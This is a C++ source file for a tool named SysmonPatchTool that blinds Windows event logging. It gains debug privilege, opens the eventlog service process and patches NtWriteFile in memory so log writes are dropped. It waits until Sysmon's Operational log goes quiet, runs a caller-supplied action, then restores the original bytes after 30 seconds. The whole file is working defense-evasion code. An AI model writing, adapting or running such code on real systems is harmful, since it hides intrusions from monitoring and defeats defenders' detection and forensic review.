#include "SysmonPatchTool.hpp"
#include <iostream>

#ifndef STATUS_SUCCESS
#define STATUS_SUCCESS ((NTSTATUS)0x00000000L)
#endif

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

typedef LONG NTSTATUS;

typedef struct _MY_CLIENT_ID {
    HANDLE UniqueProcess;
    HANDLE UniqueThread;
} MY_CLIENT_ID, * PMY_CLIENT_ID;

typedef struct _MY_OBJECT_ATTRIBUTES {
    ULONG Length;
    HANDLE RootDirectory;
    PVOID ObjectName;
    ULONG Attributes;
    PVOID SecurityDescriptor;
    PVOID SecurityQualityOfService;
} MY_OBJECT_ATTRIBUTES, * PMY_OBJECT_ATTRIBUTES;

typedef NTSTATUS(NTAPI* PFN_NtOpenProcess)(
    PHANDLE ProcessHandle,
    ACCESS_MASK DesiredAccess,
    PMY_OBJECT_ATTRIBUTES ObjectAttributes,
    PMY_CLIENT_ID ClientId
    );

typedef NTSTATUS(NTAPI* PFN_NtProtectVirtualMemory)(
    HANDLE ProcessHandle,
    PVOID* BaseAddress,
    PSIZE_T RegionSize,
    ULONG NewProtect,
    PULONG OldProtect
    );

typedef NTSTATUS(NTAPI* PFN_NtWriteVirtualMemory)(
    HANDLE ProcessHandle,
    PVOID BaseAddress,
    PVOID Buffer,
    ULONG NumberOfBytesToWrite,
    PULONG NumberOfBytesWritten
    );

static PFN_NtOpenProcess g_pNtOpenProcess = nullptr;
static PFN_NtProtectVirtualMemory g_pNtProtectVirtualMemory = nullptr;
static PFN_NtWriteVirtualMemory g_pNtWriteVirtualMemory = nullptr;

SysmonPatchTool::SysmonPatchTool()
    : m_bInitialized(false)
    , m_bIsPatched(false)
    , m_hProcess(NULL)
    , m_pNtWriteFile(NULL)
    , m_targetPID(0)
{
}

SysmonPatchTool::~SysmonPatchTool()
{
    if (m_hProcess) {
        CloseHandle(m_hProcess);
        m_hProcess = NULL;
    }
}

bool SysmonPatchTool::Initialize()
{
    if (m_bInitialized) return true;

    EnableDebugPrivilege();

    m_targetPID = FindTargetPID();
    if (!m_targetPID) return false;

    HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
    if (!hNtdll) return false;

    g_pNtOpenProcess = (PFN_NtOpenProcess)GetProcAddress(hNtdll, "NtOpenProcess");
    g_pNtProtectVirtualMemory = (PFN_NtProtectVirtualMemory)GetProcAddress(hNtdll, "NtProtectVirtualMemory");
    g_pNtWriteVirtualMemory = (PFN_NtWriteVirtualMemory)GetProcAddress(hNtdll, "NtWriteVirtualMemory");

    if (!g_pNtOpenProcess || !g_pNtProtectVirtualMemory || !g_pNtWriteVirtualMemory)
        return false;

    MY_CLIENT_ID cid;
    cid.UniqueProcess = (HANDLE)(ULONG_PTR)m_targetPID;
    cid.UniqueThread = NULL;

    MY_OBJECT_ATTRIBUTES oa;
    memset(&oa, 0, sizeof(oa));
    oa.Length = sizeof(oa);

    NTSTATUS status = g_pNtOpenProcess(
        &m_hProcess,
        PROCESS_VM_READ | PROCESS_VM_WRITE | PROCESS_VM_OPERATION,
        &oa,
        &cid
    );

    if (!NT_SUCCESS(status))
        return false;

    m_pNtWriteFile = GetProcAddress(hNtdll, "NtWriteFile");
    if (!m_pNtWriteFile) return false;

    m_bInitialized = true;
    return true;
}

bool SysmonPatchTool::IsInitialized() const
{
    return m_bInitialized;
}

bool SysmonPatchTool::Patch(std::function<void()> onPatched)
{
    if (!m_bInitialized || m_bIsPatched) return false;

    BYTE patchBytes[] = { 0xB8, 0x00, 0x00, 0x00, 0x00, 0xC3 };
    PVOID addr = m_pNtWriteFile;
    SIZE_T size = sizeof(patchBytes);
    ULONG oldProt;

    if (!NT_SUCCESS(g_pNtProtectVirtualMemory(m_hProcess, &addr, &size, PAGE_EXECUTE_READWRITE, &oldProt)))
        return false;

    ULONG written;
    g_pNtWriteVirtualMemory(m_hProcess, m_pNtWriteFile, patchBytes, sizeof(patchBytes), &written);
    g_pNtProtectVirtualMemory(m_hProcess, &addr, &size, oldProt, &oldProt);

    m_bIsPatched = true;

    if (onPatched) {
        ThreadParams* params = new ThreadParams();
        params->instance = this;
        params->callback = onPatched;
        CreateThread(NULL, 0, WaitThread, params, 0, NULL);
    }

    return true;
}

bool SysmonPatchTool::IsPatched() const
{
    return m_bIsPatched;
}

bool SysmonPatchTool::Restore()
{
    if (!m_bInitialized) return false;
    CreateThread(NULL, 0, RestoreThread, this, 0, NULL);
    return true;
}

uint32_t SysmonPatchTool::GetTargetPID() const
{
    return m_targetPID;
}

std::wstring SysmonPatchTool::GetLastEventTime() const
{
    return GetLastSysmonEventTime();
}

DWORD WINAPI SysmonPatchTool::WaitThread(LPVOID param)
{
    ThreadParams* params = static_cast<ThreadParams*>(param);

    while (true) {
        std::wstring lastEvent = params->instance->GetLastSysmonEventTime();
        if (params->instance->IsOlderThan(lastEvent, 10)) break;
        Sleep(500);
    }

    if (params->callback) {
        params->callback();
    }

    delete params;
    return 0;
}

DWORD WINAPI SysmonPatchTool::RestoreThread(LPVOID param)
{
    SysmonPatchTool* instance = static_cast<SysmonPatchTool*>(param);

    Sleep(30000);

    BYTE restoreBytes[6] = { 0x4C, 0x8B, 0xD1, 0xB8, 0x08, 0x00 };
    PVOID addr = instance->m_pNtWriteFile;
    SIZE_T size = 6;
    ULONG oldProt;

    g_pNtProtectVirtualMemory(instance->m_hProcess, &addr, &size, PAGE_EXECUTE_READWRITE, &oldProt);

    ULONG written;
    g_pNtWriteVirtualMemory(instance->m_hProcess, instance->m_pNtWriteFile, restoreBytes, 6, &written);
    g_pNtProtectVirtualMemory(instance->m_hProcess, &addr, &size, oldProt, &oldProt);

    instance->m_bIsPatched = false;

    return 0;
}

void SysmonPatchTool::EnableDebugPrivilege()
{
    HANDLE hToken;
    TOKEN_PRIVILEGES tp;
    LUID luid;

    if (OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) {
        if (LookupPrivilegeValue(NULL, SE_DEBUG_NAME, &luid)) {
            tp.PrivilegeCount = 1;
            tp.Privileges[0].Luid = luid;
            tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
            AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL);
        }
        CloseHandle(hToken);
    }
}

uint32_t SysmonPatchTool::FindTargetPID()
{
    SC_HANDLE scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
    if (!scm) return 0;

    SC_HANDLE svc = OpenServiceW(scm, L"eventlog", SERVICE_QUERY_STATUS);
    if (!svc) {
        CloseServiceHandle(scm);
        return 0;
    }

    SERVICE_STATUS_PROCESS ssp;
    memset(&ssp, 0, sizeof(ssp));
    DWORD needed = 0;

    if (QueryServiceStatusEx(svc, SC_STATUS_PROCESS_INFO,
        reinterpret_cast<LPBYTE>(&ssp), sizeof(ssp), &needed)) {
        CloseServiceHandle(svc);
        CloseServiceHandle(scm);
        return ssp.dwProcessId;
    }

    CloseServiceHandle(svc);
    CloseServiceHandle(scm);
    return 0;
}

std::wstring SysmonPatchTool::GetLastSysmonEventTime() const
{
    const wchar_t* logName = L"Microsoft-Windows-Sysmon/Operational";
    const wchar_t* query = L"*";

    EVT_HANDLE hQuery = EvtQuery(NULL, logName, query,
        EvtQueryReverseDirection | EvtQueryTolerateQueryErrors);
    if (!hQuery) return L"";

    EVT_HANDLE hEvent = NULL;
    DWORD returned = 0;

    if (!EvtNext(hQuery, 1, &hEvent, INFINITE, 0, &returned)) {
        EvtClose(hQuery);
        return L"";
    }

    DWORD bufferUsed = 0;
    EvtRender(NULL, hEvent, EvtRenderEventXml, 0, NULL, &bufferUsed, NULL);

    if (GetLastError() != ERROR_INSUFFICIENT_BUFFER) {
        EvtClose(hEvent);
        EvtClose(hQuery);
        return L"";
    }

    wchar_t* xml = new wchar_t[bufferUsed / sizeof(wchar_t)];
    if (!EvtRender(NULL, hEvent, EvtRenderEventXml, bufferUsed, xml, &bufferUsed, NULL)) {
        delete[] xml;
        EvtClose(hEvent);
        EvtClose(hQuery);
        return L"";
    }

    std::wstring xmlStr(xml);
    delete[] xml;
    EvtClose(hEvent);
    EvtClose(hQuery);

    size_t pos = xmlStr.find(L"SystemTime='");
    if (pos != std::wstring::npos) {
        pos += wcslen(L"SystemTime='");
        size_t end = xmlStr.find(L"'", pos);
        if (end != std::wstring::npos)
            return xmlStr.substr(pos, end - pos);
    }

    return L"";
}

bool SysmonPatchTool::IsOlderThan(const std::wstring& isoTime, DWORD seconds) const
{
    if (isoTime.empty()) return false;

    SYSTEMTIME eventTime;
    memset(&eventTime, 0, sizeof(eventTime));

    int year, month, day, hour, minute, second;
    int fullMillis;

    if (swscanf_s(isoTime.c_str(), L"%4d-%2d-%2dT%2d:%2d:%2d.%dZ",
        &year, &month, &day, &hour, &minute, &second, &fullMillis) < 7)
        return false;

    eventTime.wYear = (WORD)year;
    eventTime.wMonth = (WORD)month;
    eventTime.wDay = (WORD)day;
    eventTime.wHour = (WORD)hour;
    eventTime.wMinute = (WORD)minute;
    eventTime.wSecond = (WORD)second;
    eventTime.wMilliseconds = (WORD)(fullMillis / 10000);

    FILETIME ftEvent, ftNow;
    SystemTimeToFileTime(&eventTime, &ftEvent);
    GetSystemTimeAsFileTime(&ftNow);

    ULARGE_INTEGER uiEvent, uiNow;
    uiEvent.LowPart = ftEvent.dwLowDateTime;
    uiEvent.HighPart = ftEvent.dwHighDateTime;
    uiNow.LowPart = ftNow.dwLowDateTime;
    uiNow.HighPart = ftNow.dwHighDateTime;

    ULONGLONG diff100ns = uiNow.QuadPart - uiEvent.QuadPart;
    ULONGLONG diffSeconds = diff100ns / 10000000ULL;

    return diffSeconds > seconds;
}